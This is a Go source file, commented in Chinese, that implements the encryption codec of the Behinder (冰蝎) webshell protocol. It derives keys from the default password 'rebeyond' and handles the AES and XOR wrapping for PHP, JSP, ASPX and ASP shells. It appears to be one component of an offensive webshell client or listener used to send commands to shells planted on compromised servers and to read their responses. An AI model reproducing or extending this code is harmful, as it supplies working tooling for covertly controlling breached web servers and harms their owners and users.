// Package codec 是冰蝎（Behinder v3/v4 默认协议）的加解密层。
//
// 冰蝎与哥斯拉最大的不同：**它只有口令，没有密钥**。16 字节 AES 密钥是
// md5(口令) 前 16 位十六进制字符（默认口令 rebeyond → e45e329feb5d925b），
// 所以「连接一台冰蝎马」在参数上比哥斯拉少一项，这也是监听器 add 指令必须
// 按引擎分流的原因（见 bridge/console.go）。
//
// 四种脚本语言各有各的封装（与 Behinder 客户端逐字节对齐）：
//
//	php   AES-128-CBC（IV 全 0）→ base64，请求体前面带一个换行
//	jsp   AES-128-ECB → base64（shell.jsp 用 readLine 读第一行，不能带换行）
//	aspx  AES-128-CBC（IV = 密钥本身）→ 原始字节（shell.aspx 直接 BinaryRead）
//	asp   XOR（密钥字节第 (i+1)&15 位）→ 原始字节（shell.asp 自己异或后 execute）
//
// 响应侧：php/jsp 回 base64、aspx/asp 回原始字节，与请求对称。
package codec

import (
	"bytes"
	"crypto/aes"
	"crypto/cipher"
	"crypto/md5"
	"encoding/base64"
	"encoding/hex"
	"fmt"
	"strings"
)

// Lang 是冰蝎马的脚本类型。
type Lang string

// 四种脚本类型（与 Behinder 客户端的 shellEntity.type 一致）。
const (
	LangPHP  Lang = "php"
	LangJSP  Lang = "jsp"
	LangASPX Lang = "aspx"
	LangASP  Lang = "asp"
)

// KeyLen 是冰蝎密钥长度：md5 十六进制串的前 16 个字符。
const KeyLen = 16

// KeyFromPass 由口令派生密钥：md5(口令) 的十六进制串取前 16 位。
//
// 与服务端马文件里的 `$key="e45e329feb5d925b"`（默认口令 rebeyond）逐字节一致。
func KeyFromPass(pass string) string {
	sum := md5.Sum([]byte(pass))
	return hex.EncodeToString(sum[:])[:KeyLen]
}

// NormalizeLang 归一脚本类型：接受 php/jsp/jspx/aspx/ashx/asp，也接受
// 直接给 URL（按后缀推断）。
func NormalizeLang(s string) (Lang, error) {
	v := strings.ToLower(strings.TrimSpace(s))
	if i := strings.IndexAny(v, "?#"); i >= 0 {
		v = v[:i]
	}
	if i := strings.LastIndex(v, "/"); i >= 0 && strings.Contains(v[:i], ":") {
		v = v[i+1:] // 传进来的是 URL，只看文件名
	}
	if i := strings.LastIndex(v, "."); i >= 0 {
		v = v[i+1:]
	}
	switch v {
	case "php", "php3", "php4", "php5", "phtml", "pht":
		return LangPHP, nil
	case "jsp", "jspx", "jspf":
		return LangJSP, nil
	case "aspx", "ashx", "asmx", "ascx":
		return LangASPX, nil
	case "asp", "asa", "cer", "cdx":
		return LangASP, nil
	}
	return "", fmt.Errorf("无法识别的脚本类型 %q（应为 php / jsp / aspx / asp）", s)
}

// DetectLangFromURL 从马地址推断脚本类型。
func DetectLangFromURL(addr string) (Lang, error) {
	return NormalizeLang(addr)
}

// Codec 是一条冰蝎连接的编解码器。
type Codec struct {
	lang Lang
	key  []byte
}

// New 构造编解码器。key 必须是 16 字节（md5 前 16 位）。
func New(lang Lang, key string) (*Codec, error) {
	if len(key) != KeyLen {
		return nil, fmt.Errorf("冰蝎密钥应为 %d 字节（md5(口令) 的前 16 位），实际 %d: %q", KeyLen, len(key), key)
	}
	switch lang {
	case LangPHP, LangJSP, LangASPX, LangASP:
	default:
		return nil, fmt.Errorf("不支持的冰蝎脚本类型: %s", lang)
	}
	return &Codec{lang: lang, key: []byte(key)}, nil
}

// Lang 返回脚本类型。
func (c *Codec) Lang() Lang { return c.lang }

// Key 返回密钥。
func (c *Codec) Key() string { return string(c.key) }

// ContentType 返回请求体的 Content-Type（与 Behinder 客户端一致）。
func (c *Codec) ContentType() string {
	switch c.lang {
	case LangPHP:
		return "application/x-www-form-urlencoded"
	case LangASPX, LangASP:
		return "application/octet-stream"
	}
	return ""
}

// Encode 把明文载荷编成请求体。
func (c *Codec) Encode(plain []byte) ([]byte, error) {
	switch c.lang {
	case LangPHP:
		ct, err := c.encryptCBC(plain, c.zeroIV())
		if err != nil {
			return nil, err
		}
		out := make([]byte, 0, base64.StdEncoding.EncodedLen(len(ct))+1)
		out = append(out, '\n')
		out = append(out, base64.StdEncoding.EncodeToString(ct)...)
		return out, nil

	case LangJSP:
		ct, err := c.encryptECB(plain)
		if err != nil {
			return nil, err
		}
		return []byte(base64.StdEncoding.EncodeToString(ct)), nil

	case LangASPX:
		return c.encryptCBC(plain, c.key)

	default: // ASP
		return xorKey(plain, c.key), nil
	}
}

// Decode 把响应体解成明文。
func (c *Codec) Decode(raw []byte) ([]byte, error) {
	if len(raw) == 0 {
		return nil, nil
	}
	switch c.lang {
	case LangPHP:
		ct, err := b64decode(bytes.TrimSpace(raw))
		if err != nil {
			return nil, fmt.Errorf("响应不是合法 base64（前 200 字节: %s）", snippet(raw))
		}
		return c.decryptCBC(ct, c.zeroIV())

	case LangJSP:
		ct, err := b64decode(bytes.TrimSpace(raw))
		if err != nil {
			return nil, fmt.Errorf("响应不是合法 base64（前 200 字节: %s）", snippet(raw))
		}
		return c.decryptECBFlexible(ct)

	case LangASPX:
		// 我们的 ASPX 载荷回 base64；冰蝎原版载荷回原始字节——两种都认。
		// 注意不能对原始字节做 TrimSpace：密文里出现空白字节会被削掉，
		// 长度不再是 16 的整数倍。
		if ct, err := b64decode(bytes.TrimSpace(raw)); err == nil {
			if out, derr := c.decryptCBC(ct, c.key); derr == nil {
				return out, nil
			}
		}
		return c.decryptCBC(raw, c.key)

	default: // ASP：XOR → base64（我们的载荷）；原版载荷是直接 XOR 的明文
		raw = bytes.TrimPrefix(raw, []byte{0xEF, 0xBB, 0xBF}) // ASP.NET 偶尔带 UTF-8 BOM
		plain := xorKey(raw, c.key)
		if isPrintable(plain) {
			if dec, err := b64decode(plain); err == nil && len(dec) > 0 && isPrintable(dec) {
				return dec, nil
			}
		}
		return plain, nil
	}
}

// ---------------------------------------------------------------- 基础算法

func (c *Codec) zeroIV() []byte { return make([]byte, aes.BlockSize) }

func (c *Codec) encryptCBC(plain, iv []byte) ([]byte, error) {
	blk, err := aes.NewCipher(c.key)
	if err != nil {
		return nil, err
	}
	buf := pkcs5Pad(clone(plain), aes.BlockSize)
	out := make([]byte, len(buf))
	cipher.NewCBCEncrypter(blk, iv).CryptBlocks(out, buf)
	return out, nil
}

func (c *Codec) decryptCBC(ct, iv []byte) ([]byte, error) {
	if len(ct) == 0 || len(ct)%aes.BlockSize != 0 {
		return nil, fmt.Errorf("密文长度 %d 不是 %d 的整数倍", len(ct), aes.BlockSize)
	}
	blk, err := aes.NewCipher(c.key)
	if err != nil {
		return nil, err
	}
	out := make([]byte, len(ct))
	cipher.NewCBCDecrypter(blk, iv).CryptBlocks(out, ct)
	return pkcs5Unpad(out)
}

func (c *Codec) encryptECB(plain []byte) ([]byte, error) {
	blk, err := aes.NewCipher(c.key)
	if err != nil {
		return nil, err
	}
	buf := pkcs5Pad(clone(plain), aes.BlockSize)
	out := make([]byte, len(buf))
	for i := 0; i < len(buf); i += aes.BlockSize {
		blk.Encrypt(out[i:], buf[i:])
	}
	return out, nil
}

func (c *Codec) decryptECB(ct []byte) ([]byte, error) {
	if len(ct) == 0 || len(ct)%aes.BlockSize != 0 {
		return nil, fmt.Errorf("密文长度 %d 不是 %d 的整数倍", len(ct), aes.BlockSize)
	}
	blk, err := aes.NewCipher(c.key)
	if err != nil {
		return nil, err
	}
	out := make([]byte, len(ct))
	for i := 0; i < len(ct); i += aes.BlockSize {
		blk.Decrypt(out[i:], ct[i:])
	}
	return pkcs5Unpad(out)
}

// decryptECBFlexible 兼容冰蝎原版载荷在密文尾部追加的 magic 字节
// （数量 = hex(密钥前两位) % 16）：先按原样解，失败再逐字节削尾重试。
func (c *Codec) decryptECBFlexible(ct []byte) ([]byte, error) {
	out, err := c.decryptECB(ct)
	if err == nil {
		return out, nil
	}
	magic := 0
	if len(c.key) >= 2 {
		if v, e := hex.DecodeString(string(c.key[:2])); e == nil && len(v) == 1 {
			magic = int(v[0]) % 16
		}
	}
	for n := 1; n <= 16; n++ {
		cut := len(ct) - n
		if cut <= 0 || cut%aes.BlockSize != 0 {
			continue
		}
		if out, e := c.decryptECB(ct[:cut]); e == nil {
			return out, nil
		}
	}
	return nil, fmt.Errorf("AES-ECB 解密失败（magic 猜测 %d，响应 %d 字节）", magic, len(ct))
}

func xorKey(in, key []byte) []byte {
	out := make([]byte, len(in))
	for i := 0; i < len(in); i++ {
		out[i] = in[i] ^ key[(i+1)&0xF]
	}
	return out
}

func pkcs5Pad(b []byte, block int) []byte {
	n := block - len(b)%block
	return append(b, bytes.Repeat([]byte{byte(n)}, n)...)
}

func pkcs5Unpad(b []byte) ([]byte, error) {
	if len(b) == 0 {
		return nil, fmt.Errorf("明文为空")
	}
	n := int(b[len(b)-1])
	if n == 0 || n > aes.BlockSize || n > len(b) {
		return nil, fmt.Errorf("PKCS5 填充非法（末字节 %d）", n)
	}
	for _, v := range b[len(b)-n:] {
		if int(v) != n {
			return nil, fmt.Errorf("PKCS5 填充非法")
		}
	}
	return b[:len(b)-n], nil
}

func clone(b []byte) []byte {
	out := make([]byte, len(b))
	copy(out, b)
	return out
}

// b64decode 容忍空白、换行与缺失的尾部填充（部分马用不带 = 的 base64）。
func b64decode(in []byte) ([]byte, error) {
	s := strings.Map(func(r rune) rune {
		switch r {
		case ' ', '\r', '\n', '\t', 0:
			return -1
		}
		return r
	}, string(in))
	if s == "" {
		return nil, fmt.Errorf("空 base64")
	}
	if pad := len(s) % 4; pad != 0 {
		s += strings.Repeat("=", 4-pad)
	}
	if out, err := base64.StdEncoding.DecodeString(s); err == nil {
		return out, nil
	}
	return base64.URLEncoding.DecodeString(s)
}

func isPrintable(b []byte) bool {
	if len(b) == 0 {
		return false
	}
	bad := 0
	for _, c := range b {
		if c < 0x09 || (c > 0x0D && c < 0x20) || c == 0x7F {
			bad++
		}
	}
	return bad*20 < len(b) // 允许极少量控制字符
}

func snippet(b []byte) string {
	s := strings.ReplaceAll(string(b), "\n", " ")
	if len(s) > 200 {
		s = s[:200] + "..."
	}
	return s
}
